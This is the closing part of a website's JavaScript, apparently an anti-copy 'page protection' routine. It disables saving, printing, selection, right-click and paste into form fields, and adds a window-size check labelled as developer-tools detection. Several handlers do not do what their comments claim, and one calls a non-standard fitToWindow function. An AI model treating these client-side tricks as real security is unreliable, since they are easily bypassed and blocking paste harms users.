            e.preventDefault();
            return false;
        }
        // Ctrl+C (Copy) - optional, comment out if you want to allow copying
        // if (e.ctrlKey && e.key === 'c') {
        //     e.preventDefault();
        //     return false;
        // }
        // Ctrl+S (Save)
        if (e.ctrlKey && e.key === 's') {
            e.preventDefault();
            return false;
        }
        // Ctrl+P (Print)
        if (e.ctrlKey && e.key === 'p') {
            e.preventDefault();
            return false;
        }
    });

    // Disable text selection
    document.addEventListener('selectstart', function(e) {
        e.preventDefault();
        return false;
    });

    // Disable drag and drop
    document.addEventListener('dragstart', function(e) {
        e.preventDefault();
        return false;
    });

    // Prevent opening dev tools (basic detection)
    var devtools = {
        isOpen: false,
        toggle: false
    };
    
    var threshold = 160;
    var distance = 0;
    
    document.addEventListener('mousemove', function(e){
        if (e.clientY < threshold || e.clientY > window.innerHeight - threshold) {
            setTimeout(function(){
                if (window.outerHeight - window.innerHeight > threshold || window.outerWidth - window.innerWidth > threshold) {
                    if (!devtools.toggle) {
                        devtools.toggle = true;
                        console.log('%c Page protection active - Developer tools detected!', 'color: red; font-size: 16px; font-weight: bold;');
                    }
                } else if (devtools.toggle) {
                    devtools.toggle = false;
                    devtools.isOpen = false;
                    console.log('%c Page protection restored', 'color: green;');
                }
            }, 500);
        }
    });

    // Hide common inspection elements
    document.addEventListener('mouseover', function(e) {
        if (e.target.tagName === 'SCRIPT' || e.target.tagName === 'STYLE' || e.target.tagName === 'LINK') {
            e.preventDefault();
            e.stopPropagation();
        }
    }, true);

    // Disable inspect element via mouse
    document.addEventListener('mousedown', function(e) {
        if (e.button === 2) {
            e.preventDefault();
            return false;
        }
    }, true);

    // Block viewing page source via right-click
    document.body.addEventListener('DOMSubtreeModified', function() {
        setTimeout(function() {
            if (window.outerHeight !== window.innerHeight || window.outerWidth !== window.innerWidth) {
                window.fitToWindow();
            }
        }, 100);
    });

    // Prevent copy from input fields (optional security)
    document.querySelectorAll('input, textarea, select').forEach(function(el) {
        el.addEventListener('copy', function(e) {
            e.preventDefault();
            return false;
        });
        el.addEventListener('cut', function(e) {
            e.preventDefault();
            return false;
        });
        el.addEventListener('paste', function(e) {
            e.preventDefault();
            return false;
        });
    });

    // Additional protection for mobile devices
    if (navigator.userAgent.match(/Android|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i)) {
        document.addEventListener('touchstart', function(e) {
            if (e.touches.length > 1) {
                e.preventDefault();
            }
        }, { passive: false });
    }
})();

// INIT
restoreSession();
updateCalc();
goTo('page-landing');